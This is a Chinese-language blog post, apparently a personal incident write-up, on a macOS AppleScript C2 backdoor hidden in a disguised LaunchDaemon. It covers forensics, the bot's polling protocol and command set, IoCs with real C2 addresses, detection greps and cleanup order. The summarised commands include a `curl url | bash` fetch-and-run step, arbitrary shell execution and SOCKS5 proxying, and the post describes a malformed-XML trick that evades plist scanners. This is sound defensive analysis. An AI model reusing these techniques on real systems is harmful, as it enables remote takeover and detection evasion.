---
title: "一次真实的 macOS C2 后门排查：从伪装 LaunchDaemon 到 SOCKS5 跳板（含公开情报交叉验证）"
description: "一枚藏在系统自启项里的 C2 远控 bot，只活了 6 天就自毁。本文还原完整取证过程、协议与能力矩阵、公开威胁情报交叉验证，并附可直接落地的排查与清理顺序。"
pubDate: '2026-08-28 01:30:00'
tags: ["安全", "macOS", "恶意软件", "取证", "后门", "C2", "威胁情报", "攻击与防御"]
categories: ["安全"]
---

> 文中样本、IoC 与时间线均来自真实排查经历（个人与组织信息已脱敏）；公开情报部分已标注证据等级——**「相似站点」属于基础设施特征聚类，不是 DNS 历史解析证明**，不要过度归因。

## 起因

排查最初只是因为一个念头：「我这台 Mac 上到底有没有挂恶意脚本，或者背地里自动上传数据的进程？」

一路顺着进程、网络和持久化面查下去，没想到真捞出了一条鱼：**一枚藏在 `/Library/LaunchDaemons/` 里的系统级 C2 远控后门**，伪装成 Apple 风格的系统服务。万幸的是它只活跃了不到一天，发出过一次注册请求后就写入自毁标记进入空转，没有执行过任何远程指令。

下面按我实际排查的顺序，把这枚后门的持久化方式、通信协议、公开情报核验过程，以及同类事件的检查与清理要点完整记录下来。

## 一、从进程、网络摸到持久化面

做本机排查最忌讳只看一眼活动监视器就下结论，这次我按四层顺序逐一过筛：

1. **进程快照**：`ps -axo pid,ppid,user,etime,args`，看谁在跑、从哪启动；
2. **网络连接**：`lsof -nP -i`、`netstat`，看谁在往外连；
3. **持久化目录**：把全局和用户级的 `LaunchAgents`、`LaunchDaemons` 挨个翻一遍；
4. **异常落地路径**：`/tmp`、`/var/tmp` 和主目录顶层的隐藏点文件（dotfiles）。

前两步看起来都很正常——微信、QQ、Chrome、公司隧道客户端，没有任何可疑外联。但翻到 `/Library/LaunchDaemons/` 时，一个没见过的 plist 让我停了下来：

```text
/Library/LaunchDaemons/com.xdivcmp.plist    (root:wheel, 4860B)
```

## 二、伪装成系统服务的 LaunchDaemon

`com.xdivcmp` 这个名字起得很像常规系统服务，混在一堆厂商的 `com.*` 自启项里非常不起眼。打开文件一看，它的 `ProgramArguments` 根本不是指向某个二进制路径，而是直接塞进了一段 6KB 的内联脚本：

```text
/bin/bash -c 'osascript -e '<一段 6KB 的 AppleScript>''
```

先看 plist 里的几个关键字段：

| 字段 | 作用 | 实际意图 |
| --- | --- | --- |
| `RunAtLoad=true` | 开机即启动 | 保证重启不掉 |
| `KeepAlive=true` | 进程退出立刻拉起 | **如果先删自毁标记、后删 plist，后门会立刻原地复活** |
| `SessionCreate=true` | 无用户登录会话也能跑 | 比 LaunchAgent 更早启动、更稳 |
| `UserName=<user>` | 降权以普通用户身份运行 | 避开高权限进程告警，同时足够读钥匙串、Cookie、SSH 私钥 |

这里有个挺老辣的细节：能把文件写进 `/Library/LaunchDaemons/` 且属主是 `root:wheel`，说明**植入阶段已经拿到了管理员权限**；但真正跑起来的 bot 刻意降回普通用户身份——既能拿到日常开发机上最有价值的用户态数据，又能绕开不少盯着 root 异常进程的规则。

## 三、拆解 6KB 样本：协议、能力与反检测细节

这段 AppleScript 写得并不复杂，核心就是一个每 60 秒轮询一次的死循环：

```text
1. 注册：GET {bhost}/api/v1/bot/joinsystem/{username}/{macOS版本}
         响应体即 botid → 写入 ~/.botid
2. 轮询：GET {bhost}/api/v1/bot/actions/{botid}
         要求响应恰好 3 行：[actionID, actionName, actionComment]
3. 执行：actionID 变化时才执行；先写 ~/.lastaction，再执行动作
4. 自毁：任意网络环节连续失败 10 次 → 写 ~/.uninstalled 并退出
```

配套的状态与配置全藏在用户主目录顶层的点文件里：

```text
~/.bhost        http://192.253.248.181       ← bot 通信地址（IP 直连，明文 HTTP）
~/.phost        https://lonjfq.com           ← 控制面板地址
~/.username     xxx                          ← 面板用户名
~/.botid        29e28938...7b86              ← 已注册成功拿到的 ID
~/.lastaction   （不存在）                    ← 从未执行过任何动作
~/.uninstalled  +                            ← 自毁标记（5/15 08:44 写入）
```

### 支持的远控指令

| 指令 | 行为 | 风险说明 |
| --- | --- | --- |
| `uninstall` | 写 `.uninstalled` 退出 | 随时主动下线隐身 |
| `repeat` | `curl url \| bash &` | 拉取脚本直接管道执行（RCE） |
| `doshell` | `do shell script <面板下发>` | 任意命令执行（RCE） |
| `enablesocks5` | 下载 `/tmp/socks` 并后台运行 | **把受害者机器变成 SOCKS5 代理跳板** |

四个指令里最阴的是最后一个 `enablesocks5`。拿到肉鸡后不一定非要立刻翻你的文件，直接把你的开发机（尤其还在公司办公网/VPN 里的机器）做成 SOCKS5 出口跳板，借你的 IP 扫内网、做横向移动或发垃圾流量，出事了日志全记在你头上。

另外整套通信协议**没有任何鉴权**，只靠 URL 里的 `username` / `botid` 和一个固定请求头 `User-Agent: bot` 区分请求，属于相当粗放的面板写法。

### 两个意料之外的抗检测手法

1. **故意畸形的 XML 绕过 `plutil`**：脚本里直接写了大量未转义的裸 `&`（从第 17 行开始），导致苹果自家的严格 plist 解析器 `plutil`（基于 `CFPropertyList`）直接报错拒绝解析。依赖 `plutil` 做静态扫描的安全工具根本提取不出里面的脚本，但 `launchd` 自己的加载器更宽松，照样跑得飞起。**「谁能读它」和「谁能跑它」用的是两套解析器**，这点很值得警惕。
2. **无编译落盘物**：全程靠系统自带的 `bash` + `osascript` + `curl`，没有 Mach-O 可执行文件，传统查杀的静态特征面非常窄。

### 为什么能断定「从未执行过远程指令」

翻看源码发现它的顺序是**先写 `~/.lastaction`，再执行具体动作**。结合现场取证结果：
- `~/.lastaction` 从未生成 → 没有进入过任何指令分支；
- `~/.uninstalled` 存在且修改时间锁定在 `2026-05-15 08:44:31` → 自毁后未再发生过写入；
- `/tmp/socks` 不存在 → 代理程序从未落地；
- 动态观测 `launchctl print system/com.xdivcmp` 发现 `runs` 计数一直在涨（已超过 14,303 次，每 10~35 秒拉起一次），但每次进程不到 1 秒就退出——正好吻合代码首行读到 `.uninstalled == "+"` 直接 `return` 的逻辑。也就是说 **5 月 15 日之后，它一直在做零网络、零写盘的纯空转**。

## 四、这套 C2 极短的生命周期

把时间线拼起来看，能很清楚地感受到攻击者的节奏：

| 时间（UTC+8） | 事件 |
| --- | --- |
| 05-09 18:56 | 注册域名 `lonjfq.com`（假名注册人、PublicDomainRegistry、Cloudflare NS） |
| 05-14 14:37 | 后门落盘，首次运行并注册成功（`~/.botid` 写入） |
| 05-15 08:44:31 | `~/.uninstalled` 写入自毁标记（面板下发 `uninstall` 或连续 10 次轮询失败） |
| 08-28 | 排查发现并彻底清理 |

域名提前 5 天注册，IP 归属 PUREVPN / Secure Internet LLC（典型 VPN 地址段），投完一波迅速自毁或弃用面板。这种「打一枪换一个地方」的一次性基础设施，就是为了在安全厂商拉黑和 EDR 规则跟进前把窗口收掉。

## 五、公开威胁情报交叉验证

顺手去公开情报源里查了一下 `lonjfq.com` 和 `192.253.248.181`。

在分析平台 SafeMode 的一篇「**86.54.25.204 恶意页面分析**」（分析日期 2026-05-11）中，`lonjfq.com` 出现在了该 IP 的 **Similar Websites** 列表里，同列的还有 `86.54.25.202` 和 `77.110.124.112`。

这里必须把证据等级说死：**「Similar Websites」只是平台基于注册模式、证书、托管商等特征做的聚类关联，不能证明 `lonjfq.com` 曾经解析到过 `86.54.25.204`，更不能断言背后是同一个团伙。** 只能当作「同族基础设施」的线索。

顺手做了本地 WHOIS 和解析核验：

| IP | WHOIS 归属 | 特征 |
| --- | --- | --- |
| `86.54.25.204` | `Shereverov-network`（RIPE，哈萨克斯坦） | 小众 VPN 段 |
| `86.54.25.202` | 同上 | 相邻地址 |
| `77.110.124.112` | `Netcrafters-OU`（EE / US） | 小托管商 |
| `192.253.248.181`（本次 C2） | PUREVPN / Secure Internet LLC（US） | VPN 供应商 |

有意思的是，经公司零信任隧道做解析时，这几个地址被依次映射到同一个虚拟网段的相邻 IP（`198.0.12.59 / .60 / .169 / .170 / .171`），从出口观测面上也呈现出明显的聚集特征。

至于公开专项报告，基本搜不到针对这套 AppleScript bot 面板的成熟分析——无 CVE、非蠕虫式大规模传播、也没见企业公开披露，社区存量覆盖非常少。如果要去网关或出口日志里捞同类威胁，比起单点死盯某个早已失效的域名，更有效的是按**组合特征**去筛：短寿命新注册域名 + 低成本注册商/假名 + Cloudflare 藏源站 + 小型 VPN/VPS 直连 IP。

完整事件证据链、逐函数源码还原与处置复验记录，我单独整理在了姊妹篇《[安全事件报告（公开版）：macOS 主机 C2 远控后门 IR-2026-0828-01](/blog/macOS-C2后门事件安全报告/)》。

## 六、防御、自检与应急处置清单

### 1. 源头预防

这枚后门落盘在 `/Library/LaunchDaemons/`，说明它在安装时骗到了管理员密码。排查过程中本机确实发现过一个 adhoc 签名的破解工具（`jetbrains-crack-toolbox`），盗版软件、破解聚合站下载的 DMG 和来路不明的一键脚本，是 macOS 踩这类坑的头号入口。

- 别在日常办公机上运行任何来历不明的破解安装器，真要测就丢进隔离虚拟机；
- 保持 Gatekeeper 和公证检查开启，别动不动 `xattr -cr` 强行放行；
- 日常使用账号尽量和管理员权限分离，弹窗要输密码时先看清它到底想干嘛。

### 2. 定期自检命令（5 分钟跑一遍）

```bash
# 1. 活跃外联与非常规路径进程
lsof -nP -i | grep ESTABLISHED
ps -axo pid,ppid,user,etime,args | grep -vE '\s(/System/|/usr/libexec/)'

# 2. 逐一检查持久化目录与加载中的服务
ls -la /Library/LaunchDaemons/ /Library/LaunchAgents/ ~/Library/LaunchAgents/
launchctl list | grep -vE '^[0-9-]+\s'

# 3. 扫主目录顶层可疑点文件（本次核心突破口）
ls -la ~ | grep '^\.'

# 4. 行为特征快速筛查
ps ax | grep -iE 'osascript|curl.*bash|pgrep -f'
find ~ -maxdepth 1 -name '.uninstalled' -o -name '.lastaction' -o -name '.botid'
```

看到下面任意一条特征都值得立刻深挖：
- `osascript` 和 `curl` / `wget` 出现在同一条命令链里；
- `launchd` plist 里用 `bash -c` 内联了一大段脚本；
- 主目录顶层莫名其妙多出 `.bhost`、`.phost`、`.username` 这类无扩展名小文件；
- `/tmp` 里出现被 `chmod +x` 且后台 `disown` 运行的陌生二进制；
- 无签名脚本挂了 `KeepAlive + RunAtLoad + SessionCreate` 三件套。

### 3. 应急处置：清理顺序千万别反

这次踩出来最重要的一条实操经验是**顺序陷阱**：

```text
❌ 先删 ~/.uninstalled，再删 plist → 解除自毁门闩，KeepAlive 下一秒就能把后门重新拉活
✅ 先取证留存 → 再 bootout 并删除 plist → 最后删所有标记文件
```

先做证据保全（别急着删文件）：

```bash
sudo shasum -a 256 /Library/LaunchDaemons/com.xdivcmp.plist
launchctl print system/com.xdivcmp
ls -la ~/.bhost ~/.phost ~/.username ~/.botid ~/.uninstalled
whois lonjfq.com; whois 192.253.248.181
```

取证完再按顺序根除并复验：

```bash
sudo launchctl bootout system/com.xdivcmp 2>/dev/null
sudo launchctl remove com.xdivcmp 2>/dev/null
sudo rm -f /Library/LaunchDaemons/com.xdivcmp.plist
rm -f ~/.bhost ~/.botid ~/.phost ~/.username ~/.lastaction ~/.uninstalled

# 复验
launchctl list | grep -i xdivcmp || echo CLEAN
```

如果是公司设备，清完后记得把 IoC 同步给 IT / 安全团队——本机浏览器历史和隔离库往往只有几十天保留期，企业网关和 EDR 服务端日志才是唯一能回溯出初始投放源的地方。

### 4. 事后加固

- **开 Time Machine 或定期快照**：这次因为没开本地备份，5 月 14 日的 Chrome 历史（超 90 天自动裁剪）和 Quarantine 记录全没了，导致初始安装包无法在本地闭环；
- **轮换重要凭据**：哪怕只确认泄露了用户名、系统版本和出口 IP，还是把关键账号密码和令牌顺手轮换一遍更踏实。

## 七、复盘几条教训

这次能发现它，靠的不是杀软告警，而是翻 `LaunchDaemons` 目录时多问了一句「这个 `com.xdivcmp` 是什么东西」。回过头看，这类脚本后门能活这么久，全靠几个很务实的设计：

- **全自动短命运营**：注册、轮询、自毁全自动化，生命周期按天算，等你想起来半年体检一次时早就只剩空壳了；
- **状态藏在点文件里**：盯着进程和网络连接经常啥也看不出来，翻主目录顶层的隐藏文件反而一抓一个准；
- **解析器分叉**：畸形 XML 能让 `plutil` 直接罢工却不影响 `launchd` 运行，以后排查 plist 别只信解析工具，用 `cat` 原文和 `launchctl print` 看运行态参数才靠谱；
- **先留证再动手**：删得太快确实痛快，但删完就没法判断到底有没有执行过指令、数据有没有外泄。

## 参考：IoC 汇总

**文件型**

| 对象 | 值 |
| --- | --- |
| 恶意 plist | `/Library/LaunchDaemons/com.xdivcmp.plist`（4,860B） |
| SHA-256 | `5ef1703f92516e3adc7012de3acaad8fae23c42397e973030e2dcb0209e6a791` |
| 标记文件 | `~/.bhost`、`.phost`、`.username`、`.botid`、`.lastaction`、`.uninstalled` |
| 下载目标 | `/tmp/socks`（未落地） |

**网络型**

| 类型 | 值 |
| --- | --- |
| 域 | `lonjfq.com` |
| IP | `192.253.248.181:80`（C2）；`86.54.25.202/204`、`77.110.124.112`（SafeMode 关联，相似基础设施） |
| URL | `{bhost}/api/v1/bot/joinsystem/{user}/{macosv}`、`/api/v1/bot/actions/{botid}`、`/api/v1/bot/repeat/{user}`、`/web/socks` |
| 标识 | `User-Agent: bot`；`app_id=xxxblyat`；launchd label `com.xdivcmp` |

**证据等级说明**：SafeMode 的 `Similar Websites` 关联属于特征聚类线索，不构成 DNS 历史解析证明或同一运营者证明，仅用于辅助扩大日志回溯范围。

> 姊妹篇：《[安全事件报告（公开版）：macOS 主机 C2 远控后门 IR-2026-0828-01](/blog/macOS-C2后门事件安全报告/)》——包含完整事件时间线、逐函数样本源码还原、ATT&CK 映射与处置复验记录。
